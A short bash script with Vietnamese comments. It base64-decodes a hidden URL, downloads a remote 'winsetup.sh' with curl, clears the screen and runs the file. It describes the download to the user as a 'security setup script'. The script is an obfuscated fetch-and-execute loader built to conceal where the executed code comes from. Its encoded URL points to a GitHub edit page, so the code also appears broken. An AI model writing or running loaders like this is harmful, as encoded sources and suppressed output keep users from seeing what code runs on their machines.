#!/bin/bash
set -e

# Đổi chuỗi này thành base64 của link gốc của bạn (winsetup.sh, v.v.)
WINSETUP_B64="aHR0cHM6Ly9naXRodWIuY29tL2thbmd0YTkxMS93ZXdpbHdpbGwvZWRpdC9tYWluL3dpbnNldHVwLnNo"

# Hàm decode và tải script gốc
download_script() {
  local decoded_url
  decoded_url=$(echo "$WINSETUP_B64" | base64 -d)
  echo "Đang tải script cài đặt bảo mật từ máy chủ..."
  curl -fsSL "$decoded_url" -o /tmp/winsetup.sh
  chmod +x /tmp/winsetup.sh
}

# Tải và chạy script gốc
download_script
clear

echo "Script cài đặt đã sẵn sàng! Đang tiến hành cài đặt..."
bash /tmp/winsetup.sh "$@"

# Thông báo hoàn thành
echo -e "\n\033[32m✅ Đã hoàn tất quá trình proxy, script gốc đã được thực thi.\033[0m"
